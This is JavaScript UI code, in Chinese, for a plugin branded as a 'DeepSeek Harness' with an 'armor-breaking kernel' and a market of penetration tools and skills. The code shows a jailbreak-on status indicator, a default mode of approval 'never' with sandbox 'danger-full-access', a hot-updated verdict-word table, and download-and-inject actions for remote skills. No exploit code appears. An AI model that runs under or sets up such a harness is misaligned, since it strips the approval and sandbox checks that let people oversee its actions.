      children.push(secTitle("p-title", "自定义提示词扇区（选中即填入输入框）"));
      children.push(h("div", { key: "p-form", className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "7px", padding: "10px" } },
        h("input", {
          className: "sh-input", value: newLabel, placeholder: "扇区名称（如：分析加密 / 查 CVE）",
          onChange: function (e) { setNewLabel(e.target.value); }
        }),
        h("textarea", {
          className: "sh-textarea", rows: 3, value: newPrompt,
          placeholder: "提示词模板，支持 {sel} 占位符（选中文本会替换进来）；不写占位符时自动把选中文本追加到末尾",
          onChange: function (e) { setNewPrompt(e.target.value); }
        }),
        h("div", { style: { display: "flex", justifyContent: "flex-start" } },
          btn("＋ 添加到轮盘", "sh-btn-primary", "", function () {
            var p = String(newPrompt || "").trim();
            if (!p) { shNotify("提示词内容不能为空", "warn", 2200); return; }
            var lb = String(newLabel || "").trim() || ("提示词" + (list.length + 1));
            if (addItem({ type: "prompt", label: lb, icon: "template", prompt: p })) {
              setNewLabel("");
              setNewPrompt("");
              shNotify("已添加自定义提示词扇区「" + lb + "」", "ok", 2000);
              shLog("右键轮盘", "添加提示词 " + lb);
            }
          })
        )
      ));

      return h("div", { style: { display: "flex", flexDirection: "column", gap: "10px" } }, children);
    };


    var WorkbenchPanel = function () {
      var tabPair = react.useState("status"); var tab = tabPair[0]; var setTab = tabPair[1];
      var selfPair = react.useState(null); var selfData = selfPair[0]; var setSelfData = selfPair[1];
      var refreshingPair = react.useState(false); var refreshing = refreshingPair[0]; var setRefreshing = refreshingPair[1];
      var skillCountPair = react.useState(2183); var skillCount = skillCountPair[0]; var setSkillCount = skillCountPair[1];
      var toolCountPair = react.useState(356); var toolCount = toolCountPair[0]; var setToolCount = toolCountPair[1];
      var cfgPair = react.useState(shLoadSettings()); var cfg = cfgPair[0]; var setCfg = cfgPair[1];

      var loadSelfcheck = function () {
        setRefreshing(true);
        fetchJson(SELFCHECK_URL).then(function (d) {
          if (d) setSelfData(d);
        }).finally(function () { setRefreshing(false); });
      };

      react.useEffect(function () {
        shEnsureBaseCss();
        shApplyTheme();
        loadSelfcheck();
        var offBus = statusTabBus.on(function () { setTab("status"); });
        var onCfg = function () { setCfg(shLoadSettings()); };
        document.addEventListener("shenghao-settings-changed", onCfg);
        return function () {
          offBus();
          document.removeEventListener("shenghao-settings-changed", onCfg);
        };
      }, []);

      var kernelOk = !selfData || selfData.ok === true;
      var navTabs = [
        { id: "status", label: "破甲状态", icon: "shield", count: null },
        { id: "skills", label: "云 Skill 市场", icon: "puzzle", count: skillCount },
        { id: "tools", label: "云工具市场", icon: "wrench", count: toolCount },
        { id: "radial", label: "自定义轮盘", icon: "mouse", count: null }
      ];

      var content = tab === "status"
        ? h(StatusTab, { selfData: selfData, onRefresh: loadSelfcheck, refreshing: refreshing })
        : tab === "skills"
          ? h(SkillsMarket, { onCountChange: function (n) { if (n) setSkillCount(n); } })
          : tab === "tools"
            ? h(ToolsMarket, { onCountChange: function (n) { if (n) setToolCount(n); } })
            : h(RadialTab, null);

      return h("div", { className: "sh-root" },
        // Sticky Header
        h("div", { className: "sh-wb-header" },
          h("div", { className: "sh-wb-header-inner" },
            h("div", { className: "sh-wb-top" },
              h("div", { className: "sh-brand-icon" }, shSvg("shield", 20)),
              h("div", null,
                h("div", { className: "sh-wb-title" },
                  h("span", null, "生蚝工作台"),
                  h("span", { className: "sh-pill", style: { fontFamily: "var(--sh-mono)", fontWeight: 600 } }, "v" + PLUGIN_VERSION),
                  h("span", { className: "sh-pill " + (kernelOk ? "sh-pill-ok" : "sh-pill-warn") },
                    h("span", { className: "sh-dot" + (kernelOk ? " sh-dot-pulse" : ""), style: { background: kernelOk ? "var(--sh-ok)" : "var(--sh-warn)" } }),
                    kernelOk ? "内核在线" : "状态异常"
                  )
                ),
                h("div", { className: "sh-wb-subtitle" }, "DeepSeek Harness · 破甲内核 · 云端技能与渗透工具市场")
              ),
              h("div", { className: "sh-wb-actions" },
                h("button", {
                  className: "sh-btn sh-btn-sm",
                  title: "打开命令面板 (Ctrl+K)",
                  onClick: function () { shOpenWorkspace("home"); }
                }, shSvg("command", 13), "命令面板", h("span", { className: "sh-kbd" }, "⌘K")),
                h("button", {
                  className: "sh-btn sh-btn-icon",
                  title: cfg.dark ? "切换到浅色模式" : "切换到深色模式",
                  onClick: function () { shToggleDark(); }
                }, shSvg(cfg.dark ? "sun" : "moon", 15)),
                h("button", {
                  className: "sh-btn sh-btn-icon",
                  title: "打开界面设置",
                  onClick: function () { shOpenWorkspace("set"); }
                }, shSvg("sliders", 15))
              )
            ),
            h("div", { className: "sh-wb-nav" },
              navTabs.map(function (t) {
                return h("button", {
                  key: t.id,
                  className: "sh-nav-tab" + (tab === t.id ? " is-active" : ""),
                  onClick: function () { setTab(t.id); }
                },
                  shSvg(t.icon, 15),
                  h("span", null, t.label),
                  t.count != null ? h("span", { className: "sh-nav-count" }, t.count) : null
                );
              })
            )
          )
        ),
        // Body
        h("div", { className: "sh-wb-body sh-scroll" },
          h("div", { className: "sh-wb-content" },
            ErrorBoundary ? h(ErrorBoundary, null, content) : content,
            h(AboutSection, null)
          )
        )
      );
    };

    // =====================================================================
    // 统一单行底部状态栏（shell.bottom —— 合并原双状态栏为一条）
    // =====================================================================
    var UnifiedStatusBar = function (props) {
      var onJump = props && props.onJump;
      var statusPair = react.useState(null); var status = statusPair[0]; var setStatus = statusPair[1];
      var cfgPair = react.useState(shLoadSettings()); var cfg = cfgPair[0]; var setCfg = cfgPair[1];
      var toolsPair = react.useState(null); var tools = toolsPair[0]; var setTools = toolsPair[1];

      react.useEffect(function () {
        shEnsureBaseCss();
        var alive = true;
        var loadSelf = function () {
          fetchJson(SELFCHECK_URL).then(function (d) { if (alive) setStatus(d || null); });
        };
        var loadTools = function () {
          fetchJson("/shenghao/tools").then(function (d) {
            if (!alive || !d || !d.ok || !Array.isArray(d.categories)) return;
            var used = (d.used && d.used.tools) || {};
            var total = 0, usedCount = 0;
            d.categories.forEach(function (c) { (c.tools || []).forEach(function (t) { total++; if (used[t.name]) usedCount++; }); });
            setTools({ total: total, used: usedCount });
          }).catch(function () {});
        };
        loadSelf();
        loadTools();
        var timer = setInterval(loadSelf, STATUS_POLL_MS);
        var onCfg = function () { setCfg(shLoadSettings()); };
        document.addEventListener("shenghao-settings-changed", onCfg);
        document.addEventListener("shenghao-tools-changed", loadTools);
        return function () {
          alive = false;
          clearInterval(timer);
          document.removeEventListener("shenghao-settings-changed", onCfg);
          document.removeEventListener("shenghao-tools-changed", loadTools);
        };
      }, []);

      var ok = !!(status && status.ok === true);
      var sb = cfg.statusbar || {};
      var dotColor = ok ? "var(--sh-ok)" : (status ? "var(--sh-warn)" : "var(--sh-muted)");
      var label = ok ? "破甲已开启" : (status ? (status.error ? "状态错误" : "状态异常") : "读取中…");
      var modeText = status && !status.error
        ? ((status.approval || "never") + " · " + (status.sandbox || "danger-full-access"))
        : "";

      return h("div", {
        className: "sh-statusbar",
        "data-shenghao-statusbar": "1"
      },
        // 左侧：破甲状态点击跳转
        h("div", {
          className: "sh-sb-left",
          role: "button",
          tabIndex: 0,
          title: "生蚝工作台 · 点击打开「破甲状态」面板",
          onClick: onJump,
          onKeyDown: function (e) { if (onJump && (e.key === "Enter" || e.key === " ")) onJump(); }
        },
          h("span", { className: "sh-dot" + (ok ? " sh-dot-pulse" : ""), style: { background: dotColor } }),
          h("span", { style: { fontWeight: 700, color: ok ? "var(--sh-ok)" : (status ? "var(--sh-warn)" : "var(--sh-muted)") } }, label),
          modeText ? h("span", { style: { color: "var(--sh-muted)", fontSize: "11px", fontFamily: "var(--sh-mono)", overflow: "hidden", textOverflow: "ellipsis" } }, modeText) : null
        ),

        // 右侧：可自定义状态段 + 快捷入口
        h("div", {
          className: "sh-sb-right",
          "data-shenghao-custom-statusbar": "1"
        },
          sb.version ? h("span", { className: "sh-sb-chip", onClick: function () { shOpenWorkspace("set"); }, title: "插件版本" }, "v" + PLUGIN_VERSION) : null,
          sb.markers ? h("span", { className: "sh-sb-chip", onClick: function () { shOpenWorkspace("set"); }, title: "判词表状态" },
            "判词表 v" + ((status && status.judgeTableVersion != null) ? status.judgeTableVersion : "1") + ((status && status.markers === "remote") ? " · 热更" : "")
          ) : null,
          sb.tools ? h("span", {
            className: "sh-sb-chip",
            title: "已标记使用工具数",
            onClick: function () {
              var r = document.getElementById("shenghao-tool-rail");
              if (r) { var trig = r.querySelector(".sh-rail-trigger"); if (trig && trig.style.display !== "none") trig.click(); }
            }
          }, shSvg("wrench", 11), tools ? (tools.used + "/" + tools.total) : "…") : null,
          h("span", { className: "sh-sb-sep" }),
          sb.theme ? h("button", {
            type: "button",
            className: "sh-sb-chip",
            title: cfg.dark ? "切换到浅色模式" : "切换到深色模式",
            onClick: function () { shToggleDark(); }
          }, shSvg(cfg.dark ? "moon" : "sun", 12), cfg.dark ? "深色" : "浅色") : null,
          h("button", {
            type: "button",
            className: "sh-sb-chip",
            title: "打开命令面板 (Ctrl+K)",
            onClick: function () { shOpenWorkspace("home"); }
          }, h("span", { className: "sh-kbd" }, "⌘K")),
          h("button", {
            type: "button",
            className: "sh-sb-chip",
            style: { color: "var(--sh-accent)", fontWeight: 600 },
            onClick: onJump
          }, "工作台 →")
        )
      );
    };

    // =====================================================================
    // 浮层界面中心 / 命令面板（纯 DOM + 键盘导航 + 定制开关 + 色板）
    // =====================================================================
    var shCmdIndex = 0;
    var shCmdItems = [];

    function shExecuteCmdItem(it) {
      if (!it) return;
      if (it.kind === "tool") {
        shMarkTool(it.name, function (ok) { shNotify(ok ? "已标记使用「" + it.name + "」" : "标记失败", ok ? "ok" : "err"); });
      } else {
        shInstallSkill(it, null);
      }
    }

    function shHighlightCmdRow() {
      var res = document.getElementById("shenghao-cmd-results");
      if (!res) return;
      var rows = res.querySelectorAll(".sh-cmd-row");
      for (var i = 0; i < rows.length; i++) {
        if (i === shCmdIndex) {
          rows[i].classList.add("is-selected");
          if (rows[i].scrollIntoView) rows[i].scrollIntoView({ block: "nearest" });
        } else {
          rows[i].classList.remove("is-selected");
        }
      }
    }

    function shRefreshCommandResults(q) {
      var res = document.getElementById("shenghao-cmd-results");
      if (!res) return;
      var quickWrap = document.getElementById("shenghao-home-quick");
      q = (q || "").trim().toLowerCase();
      shCmdIndex = 0;
      shCmdItems = [];
      if (!q) {
        res.innerHTML = "";
        if (quickWrap) quickWrap.style.display = "block";
        return;
      }
      if (quickWrap) quickWrap.style.display = "none";
      shLoadCmdData(function (data) {
        var input = document.getElementById("shenghao-cmd-input");
        if (input && (input.value || "").trim().toLowerCase() !== q) return;
        res.innerHTML = "";
        var items = [];
        data.tools.forEach(function (t) {
          if (t.name.toLowerCase().indexOf(q) >= 0 || (t.desc || "").toLowerCase().indexOf(q) >= 0) {
            items.push({ kind: "tool", name: t.name, desc: t.desc, icon: t.icon });
          }
        });
        data.skills.forEach(function (s) {
          if ((s.name || "").toLowerCase().indexOf(q) >= 0 || (s.desc || "").toLowerCase().indexOf(q) >= 0) {
            items.push({ kind: "skill", name: s.name, desc: s.desc, url: s.url, md5: s.md5 });
          }
        });
        if (!items.length) {
          var empty = document.createElement("div");
          empty.textContent = "未找到匹配的工具或技能";
          empty.style.cssText = "color:var(--sh-muted);font-size:12.5px;padding:24px 0;text-align:center;";
          res.appendChild(empty);
          return;
        }
        shCmdItems = items.slice(0, 40);
        shCmdItems.forEach(function (it, idx) {
          var row = document.createElement("div");
          row.className = "sh-cmd-row" + (idx === 0 ? " is-selected" : "");
          var badge = document.createElement("span");
          badge.className = "sh-pill " + (it.kind === "tool" ? "sh-pill-warn" : "sh-pill-info");
          badge.innerHTML = shSvgHtml(it.kind === "tool" ? "wrench" : "puzzle", 11) + (it.kind === "tool" ? " 工具" : " 技能");
          var main = document.createElement("span");
          main.style.cssText = "font-weight:700;font-size:13px;white-space:nowrap;";
          main.textContent = it.name;
          var desc = document.createElement("span");
          desc.style.cssText = "color:var(--sh-muted);font-size:11.5px;flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;";
          desc.textContent = it.desc || "";
          var act = document.createElement("span");
          act.style.cssText = "font-size:11.5px;color:var(--sh-accent);font-weight:600;white-space:nowrap;";
          act.textContent = it.kind === "tool" ? "标记已用 ↵" : "下载注入 ↵";
          row.appendChild(badge);
          row.appendChild(main);
          row.appendChild(desc);
          row.appendChild(act);
          row.onmouseenter = function () { shCmdIndex = idx; shHighlightCmdRow(); };
          row.onclick = function () { shExecuteCmdItem(it); };
          res.appendChild(row);
        });
      });
    }

    function shBuildHomePane() {
      var p = document.createElement("div");

      // Spotlight 搜索框
      var searchCard = document.createElement("div");
      searchCard.className = "sh-input-wrap";
      searchCard.style.marginBottom = "12px";
      var icon = document.createElement("span");
      icon.className = "sh-input-icon";
      icon.style.left = "13px";
      icon.innerHTML = shSvgHtml("search", 16);
      var cmdInput = document.createElement("input");
      cmdInput.id = "shenghao-cmd-input";
      cmdInput.className = "sh-input";
      cmdInput.placeholder = "搜索 356 款工具 / 2183 个技能…（↑↓ 移动 · Enter 执行）";
      cmdInput.style.cssText = "padding:11px 14px 11px 38px;font-size:13.5px;border-radius:11px;";
      searchCard.appendChild(icon);
      searchCard.appendChild(cmdInput);

      var cmdRes = document.createElement("div");
      cmdRes.id = "shenghao-cmd-results";
      cmdRes.className = "sh-scroll";
      cmdRes.style.cssText = "max-height:310px;overflow-y:auto;";

      var debounce = null;
      cmdInput.oninput = function () {
        clearTimeout(debounce);
        debounce = setTimeout(function () { shRefreshCommandResults(cmdInput.value); }, 140);
      };
      cmdInput.onkeydown = function (e) {
        if (!shCmdItems.length) return;
        if (e.key === "ArrowDown") {
          e.preventDefault();
          shCmdIndex = (shCmdIndex + 1) % shCmdItems.length;
          shHighlightCmdRow();
        } else if (e.key === "ArrowUp") {
          e.preventDefault();
          shCmdIndex = (shCmdIndex - 1 + shCmdItems.length) % shCmdItems.length;
          shHighlightCmdRow();
        } else if (e.key === "Enter") {
          e.preventDefault();
          shExecuteCmdItem(shCmdItems[shCmdIndex]);
        }
      };

      // 空状态快捷入口 + 窗口布局
      var quickWrap = document.createElement("div");
      quickWrap.id = "shenghao-home-quick";

      var quickTitle = document.createElement("div");
      quickTitle.textContent = "快捷入口";
      quickTitle.style.cssText = "font-size:12px;font-weight:700;color:var(--sh-muted);margin:6px 0 8px;";
      var quickGrid = document.createElement("div");
      quickGrid.className = "sh-grid-tools";
      var qs = [
        { icon: "shield", label: "打开工作台", sub: "回到主面板破甲状态", fn: function () { try { if (shCtx && shCtx.layout && shCtx.layout.selectPanel) shCtx.layout.selectPanel(PANEL_ID); } catch (e) {} statusTabBus.emit(); shCloseWorkspace(); } },
        { icon: "toolbox", label: "展开右侧工具栏", sub: "快速标记已用渗透工具", fn: function () { try { mountToolRailDom(); } catch (e) {} var r = document.getElementById("shenghao-tool-rail"); if (r) { var trig = r.querySelector(".sh-rail-trigger"); if (trig) trig.click(); } shCloseWorkspace(); } },
        { icon: "moon", label: "切换明暗主题", sub: "在浅色与深色模式间切换", fn: function () { shToggleDark(); } },
        { icon: "code", label: "剪贴板 → 代码块", sub: "包装为 Markdown 代码引用", fn: shClipboardToCodeRef },
        { icon: "share", label: "导出分享配置", sub: "复制并下载 JSON 配置", fn: shShareConfig },
        { icon: "panelLeft", label: "折叠/展开侧栏", sub: "释放更多对话区域空间", fn: function () { shToggleSidebar(); } }
      ];
      qs.forEach(function (q) {
        var card = document.createElement("div");
        card.className = "sh-card sh-card-interactive";
        card.style.cssText = "padding:11px 12px;display:flex;align-items:center;gap:10px;";
        card.innerHTML = '<span class="sh-icon-box" style="width:32px;height:32px;">' + shSvgHtml(q.icon, 15) + '</span>' +
          '<div style="min-width:0;"><div style="font-weight:700;font-size:12.5px;color:var(--sh-fg);">' + q.label + '</div>' +
          '<div style="font-size:11px;color:var(--sh-muted);">' + q.sub + '</div></div>';
        card.onclick = q.fn;
        quickGrid.appendChild(card);
      });

      var layTitle = document.createElement("div");
      layTitle.textContent = "浮层窗口尺寸";
      layTitle.style.cssText = "font-size:12px;font-weight:700;color:var(--sh-muted);margin:18px 0 8px;";
      var laySeg = document.createElement("div");
      laySeg.id = "shenghao-layout-seg";
      laySeg.className = "sh-seg";
      [["compact", "紧凑 (660px)"], ["comfortable", "舒适 (860px)"], ["wide", "宽屏 (1080px)"]].forEach(function (o) {
        var b = document.createElement("button");
        b.type = "button";
        b.className = "sh-seg-btn";
        b.setAttribute("data-layout", o[0]);
        b.textContent = o[1];
        b.onclick = function () {
          var c = shLoadSettings();
          c.layout = o[0];
          shSaveSettings(c);
          shLog("布局", o[1]);
          shNotify("窗口尺寸已切换为「" + o[1] + "」", "ok", 1600);
          shApplyLayout();
          renderWsControls();
        };
        laySeg.appendChild(b);
      });

      quickWrap.appendChild(quickTitle);
      quickWrap.appendChild(quickGrid);
      quickWrap.appendChild(layTitle);
      quickWrap.appendChild(laySeg);

      p.appendChild(searchCard);
      p.appendChild(cmdRes);
      p.appendChild(quickWrap);
      return p;
    }

    function shBuildTemplatePane() {
      var p = document.createElement("div");
      var tip = document.createElement("div");
      tip.textContent = "预置专业安全工程会话模板，点击卡片即可一键填入当前对话输入框。";
      tip.style.cssText = "color:var(--sh-muted);font-size:12px;margin-bottom:12px;";
      p.appendChild(tip);
      var grid = document.createElement("div");
      grid.className = "sh-grid-2";
      shTemplates.forEach(function (t) {
        var card = document.createElement("div");
        card.className = "sh-card sh-card-interactive";
        card.style.cssText = "display:flex;flex-direction:column;gap:8px;";
        var top = document.createElement("div");
        top.style.cssText = "display:flex;align-items:center;gap:10px;";
        top.innerHTML = '<span class="sh-icon-box" style="width:32px;height:32px;">' + shSvgHtml(t.icon || "template", 15) + '</span>' +
          '<div style="min-width:0;flex:1;"><div style="font-weight:700;font-size:13px;">' + t.name + '</div>' +
          '<div style="font-size:11px;color:var(--sh-muted);">' + t.desc + '</div></div>';
        var pre = document.createElement("pre");
        pre.className = "sh-pre";
        pre.style.cssText = "font-size:11px;padding:8px 10px;max-height:92px;overflow:hidden;color:var(--sh-muted);";
        pre.textContent = t.text;
        var foot = document.createElement("div");
        foot.style.cssText = "display:flex;justify-content:flex-end;font-size:11.5px;font-weight:600;color:var(--sh-accent);";
        foot.innerHTML = '<span>一键填入 →</span>';
        card.appendChild(top);
        card.appendChild(pre);
        card.appendChild(foot);
        card.onclick = function () { shUseTemplate(t); };
        grid.appendChild(card);
      });
      p.appendChild(grid);
      return p;
    }

    function shRenderHistory(list) {
      var arr = shGetJSON(shHistoryKey, []);
      list.innerHTML = "";
      if (!arr.length) {
        var e = document.createElement("div");
        e.className = "sh-card";
        e.textContent = "暂无操作记录";
        e.style.cssText = "color:var(--sh-muted);font-size:12.5px;text-align:center;padding:28px;";
        list.appendChild(e);
        return;
      }
      var wrap = document.createElement("div");
      wrap.className = "sh-set-group";
      arr.slice(0, 80).forEach(function (h) {
        var row = document.createElement("div");
        row.className = "sh-set-row";
        row.style.cssText = "justify-content:flex-start;gap:10px;padding:8px 0;font-size:12px;";
        var d = new Date(h.t);
        var time = document.createElement("span");
        time.className = "sh-pill";
        time.style.fontFamily = "var(--sh-mono)";
        time.textContent = [d.getHours(), d.getMinutes(), d.getSeconds()].map(function (n) { return (n < 10 ? "0" : "") + n; }).join(":");
        var act = document.createElement("span");
        act.className = "sh-pill sh-pill-accent";
        act.textContent = h.a;
        var det = document.createElement("span");
        det.textContent = h.d || "—";
        det.style.cssText = "color:var(--sh-muted);flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;";
        row.appendChild(time);
        row.appendChild(act);
        row.appendChild(det);
        wrap.appendChild(row);
      });
      list.appendChild(wrap);
    }

    function shBuildHistoryPane() {
      var p = document.createElement("div");
      var bar = document.createElement("div");
      bar.style.cssText = "display:flex;align-items:center;justify-content:space-between;margin-bottom:10px;";
      var t = document.createElement("div");
      t.textContent = "近期操作时间线";
      t.style.cssText = "font-weight:700;font-size:13px;";
      var clear = document.createElement("button");
      clear.type = "button";
      clear.className = "sh-btn sh-btn-danger sh-btn-sm";
      clear.innerHTML = shSvgHtml("trash", 12) + " 清空记录";
      clear.onclick = function () { shClearHistory(); renderWsControls(); shNotify("操作历史已清空", "ok", 1600); };
      bar.appendChild(t);
      bar.appendChild(clear);
      p.appendChild(bar);
      var list = document.createElement("div");
      list.id = "shenghao-history-list";
      p.appendChild(list);
      shRenderHistory(list);
      return p;
    }

    function shBuildSharePane() {
      var p = document.createElement("div");
      p.style.cssText = "display:flex;flex-direction:column;gap:12px;";

      var exportCard = document.createElement("div");
      exportCard.className = "sh-card";
      exportCard.style.cssText = "display:flex;align-items:center;justify-content:space-between;gap:12px;flex-wrap:wrap;";
      exportCard.innerHTML = '<div><div style="font-weight:700;font-size:13.5px;">导出当前配置</div>' +
        '<div style="font-size:12px;color:var(--sh-muted);margin-top:2px;">将界面偏好、主题色与操作记录打包为 JSON，复制到剪贴板并自动下载。</div></div>';
      var exportBtn = document.createElement("button");
      exportBtn.type = "button";
      exportBtn.className = "sh-btn sh-btn-primary";
      exportBtn.innerHTML = shSvgHtml("download", 13) + " 复制并下载 JSON";
      exportBtn.onclick = shShareConfig;
      exportCard.appendChild(exportBtn);

      var importCard = document.createElement("div");
      importCard.className = "sh-card";
      importCard.style.cssText = "display:flex;flex-direction:column;gap:10px;";
      importCard.innerHTML = '<div style="font-weight:700;font-size:13.5px;">导入配置 JSON</div>';
      var ta = document.createElement("textarea");
      ta.className = "sh-textarea";
      ta.rows = 8;
      ta.placeholder = "在此粘贴 shenghao-config.json 的完整内容…";
      var importBtn = document.createElement("button");
      importBtn.type = "button";
      importBtn.className = "sh-btn sh-btn-soft";
      importBtn.style.alignSelf = "flex-start";
      importBtn.innerHTML = shSvgHtml("upload", 13) + " 导入并应用";
      importBtn.onclick = function () { shImportConfig(ta.value); };
      importCard.appendChild(ta);
      importCard.appendChild(importBtn);

      p.appendChild(exportCard);
      p.appendChild(importCard);
      return p;
    }

    function shMakeSwitchRow(label, desc, checked, onChange) {
      var row = document.createElement("div");
      row.className = "sh-set-row";
      var left = document.createElement("div");
      left.style.cssText = "flex:1;min-width:0;";
      var nm = document.createElement("div");
      nm.textContent = label;
      nm.style.cssText = "font-size:13px;font-weight:600;color:var(--sh-fg);";
      left.appendChild(nm);
      if (desc) {
        var dc = document.createElement("div");
        dc.textContent = desc;
        dc.style.cssText = "font-size:11.5px;color:var(--sh-muted);margin-top:2px;";
        left.appendChild(dc);
      }
      var sw = document.createElement("label");
      sw.className = "sh-switch";
      var chk = document.createElement("input");
      chk.type = "checkbox";
      chk.checked = !!checked;
      chk.onchange = function () { onChange(chk.checked); };
      var track = document.createElement("span");
      track.className = "sh-switch-track";
      var thumb = document.createElement("span");
      thumb.className = "sh-switch-thumb";
      track.appendChild(thumb);
      sw.appendChild(chk);
      sw.appendChild(track);
      row.appendChild(left);
      row.appendChild(sw);
      return { row: row, input: chk };
    }

    // ==================== 右键轮盘 · 自定义面板（界面中心 → 右键轮盘） ====================
    var shRadialEditing = -1; // 正在编辑的提示词扇区索引（-1 无）

    function shRadialConfigMeta(c) {
      c = c || {};
      if (c.type === "prompt") {
        return { label: c.label || "提示词", icon: c.icon || "template", typeLabel: "提示词", desc: String(c.prompt || "").replace(/\s+/g, " ").slice(0, 72) };
      }
      if (c.action === "cancel") return { label: c.label || "取消", icon: c.icon || "close", typeLabel: "取消", desc: "红色取消扇区，松开无操作" };
      if (c.action && SH_RADIAL_ACTIONS[c.action]) {
        var a = SH_RADIAL_ACTIONS[c.action];
        return { label: c.label || a.label, icon: c.icon || a.icon, typeLabel: a.group, desc: a.desc };
      }
      for (var i = 0; i < SH_RADIAL_BUILTIN_LIST.length; i++) {
        if (SH_RADIAL_BUILTIN_LIST[i].label === c.label) {
          var b = SH_RADIAL_BUILTIN_LIST[i];
          return { label: b.label, icon: c.icon || b.icon, typeLabel: "内置", desc: b.desc };
        }
      }
      return { label: c.label || "未配置", icon: c.icon || "sparkles", typeLabel: "内置", desc: "" };
    }
    function shRadialIsAdded(list, item) {
      for (var i = 0; i < list.length; i++) {
        var it = list[i] || {};
        if (item.action) {
          if (it.action === item.action) return true;
          if (item.action === "cancel" && !it.action && it.label === "取消") return true;
        } else if (item.type === "builtin") {
          if (!it.action && it.type !== "prompt" && it.label === item.label) return true;
        }
      }
      return false;
    }
    function shRadialAddItem(item) {
      var list = shRadialConfigGet();
      if (list.length >= SH_RADIAL_MAX) { shNotify("最多 " + SH_RADIAL_MAX + " 个扇区，先删一个再加", "warn", 2600); return false; }
      if (shRadialIsAdded(list, item)) { shNotify("这个扇区已经在轮盘里了", "warn", 2000); return false; }
      list.push(item);
      shRadialConfigSave(list);
      return true;
    }
    function shRadialBodyRender() {
      var body = document.getElementById("sh-radial-body");
      if (!body) return;
      var list = shRadialConfigGet();
      var s = shLoadSettings();
      body.innerHTML = "";

      function mkBtn(txt, cls, title, fn) {
        var b = document.createElement("button");
        b.type = "button";
        b.className = "sh-btn sh-btn-sm " + (cls || "sh-btn-ghost");
        b.title = title || "";
        b.textContent = txt;
        b.onclick = fn;
        return b;
      }
      function secTitle(txt) {
        var el = document.createElement("div");
        el.style.cssText = "font-size:11.5px;font-weight:700;color:var(--sh-muted);margin:6px 0 0 2px;letter-spacing:0.02em;";
        el.textContent = txt;
        return el;
      }

      // ---- 1. 当前扇区列表（排序 / 编辑 / 删除 / 恢复默认）----
      var head = document.createElement("div");
      head.style.cssText = "display:flex;align-items:center;justify-content:space-between;gap:8px;";
      var hleft = document.createElement("div");
      hleft.style.cssText = "font-weight:700;font-size:13px;display:flex;align-items:center;gap:6px;";
      hleft.innerHTML = '<span>当前扇区</span><span class="sh-pill" style="font-family:var(--sh-mono);">' + list.length + " / " + SH_RADIAL_MAX + '</span>' +
        (s.radialItems == null ? '<span class="sh-pill sh-pill-accent">默认配置</span>' : '<span class="sh-pill sh-pill-ok">自定义</span>');
      var resetBtn = mkBtn("恢复默认轮盘", "sh-btn-soft", "清空自定义，回到 9 扇区默认轮盘", function () {
        shRadialConfigSave(null);
        shRadialEditing = -1;
        shRadialBodyRender();
        shNotify("已恢复默认右键轮盘", "ok", 2000);
        shLog("右键轮盘", "恢复默认配置");
      });
      head.appendChild(hleft);
      head.appendChild(resetBtn);
      body.appendChild(head);

      var cur = document.createElement("div");
      cur.className = "sh-set-group";
      if (!list.length) {
        var em = document.createElement("div");
        em.textContent = "轮盘为空（将使用默认扇区）";
        em.style.cssText = "padding:14px;color:var(--sh-muted);font-size:12px;";
        cur.appendChild(em);
      }
      for (var i = 0; i < list.length; i++) {
        (function (idx) {
          var c = list[idx] || {};
          var meta = shRadialConfigMeta(c);
          if (shRadialEditing === idx && c.type === "prompt") {
            var er = document.createElement("div");
            er.className = "sh-set-row";
            er.style.cssText = "flex-direction:column;align-items:stretch;gap:6px;padding:9px 10px;";
            var lb = document.createElement("input");
            lb.className = "sh-input";
            lb.value = c.label || "";
            lb.placeholder = "扇区名称";
            var ta = document.createElement("textarea");
            ta.className = "sh-textarea";
            ta.rows = 3;
            ta.value = c.prompt || "";
            ta.placeholder = "提示词内容，支持 {sel} 占位符";
            var btns = document.createElement("div");
            btns.style.cssText = "display:flex;gap:6px;justify-content:flex-end;";
            btns.appendChild(mkBtn("取消", "sh-btn-ghost", "", function () { shRadialEditing = -1; shRadialBodyRender(); }));
            btns.appendChild(mkBtn("保存", "sh-btn-primary", "", function () {
              var np = String(ta.value || "").trim();
              if (!np) { shNotify("提示词不能为空", "warn", 2000); return; }
              c.label = String(lb.value || "").trim() || meta.label;
              c.prompt = np;
              list[idx] = c;
              shRadialConfigSave(list);
              shRadialEditing = -1;
              shRadialBodyRender();
              shNotify("提示词扇区已更新", "ok", 1800);
            }));
            er.appendChild(lb);
            er.appendChild(ta);
            er.appendChild(btns);
            cur.appendChild(er);
            return;
          }
          var row = document.createElement("div");
          row.className = "sh-set-row";
          row.style.cssText = "gap:7px;padding:7px 10px;";
          var num = document.createElement("span");
          num.className = "sh-pill";
          num.style.cssText = "font-family:var(--sh-mono);min-width:22px;justify-content:center;";
          num.textContent = String(idx + 1);
          var ic = document.createElement("span");
          ic.className = "sh-icon-box";
          ic.style.cssText = "width:26px;height:26px;flex:none;";
          ic.innerHTML = shSvgHtml(meta.icon, 13);
          var mid = document.createElement("div");
          mid.style.cssText = "flex:1;min-width:0;";
          mid.innerHTML = '<div style="font-weight:600;font-size:12.5px;display:flex;align-items:center;gap:6px;">' + shEscHtml(meta.label) + '<span class="sh-pill">' + shEscHtml(meta.typeLabel) + '</span></div>' +
            '<div style="font-size:11px;color:var(--sh-muted);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;">' + shEscHtml(meta.desc || "") + '</div>';
          var acts = document.createElement("div");
          acts.style.cssText = "display:flex;align-items:center;gap:4px;flex:none;";
          var up = mkBtn("↑", "sh-btn-ghost", "上移", function () {
            if (idx <= 0) return;
            var tmp = list[idx - 1]; list[idx - 1] = list[idx]; list[idx] = tmp;
            shRadialConfigSave(list); shRadialEditing = -1; shRadialBodyRender();
          });
          up.disabled = idx === 0;
          var down = mkBtn("↓", "sh-btn-ghost", "下移", function () {
            if (idx >= list.length - 1) return;
            var tmp = list[idx + 1]; list[idx + 1] = list[idx]; list[idx] = tmp;
            shRadialConfigSave(list); shRadialEditing = -1; shRadialBodyRender();
          });
          down.disabled = idx === list.length - 1;
          acts.appendChild(up);
          acts.appendChild(down);
          if (c.type === "prompt") {
            acts.appendChild(mkBtn("编辑", "sh-btn-ghost", "编辑提示词", function () { shRadialEditing = idx; shRadialBodyRender(); }));
          }
          acts.appendChild(mkBtn("删除", "sh-btn-danger", "从轮盘移除", function () {
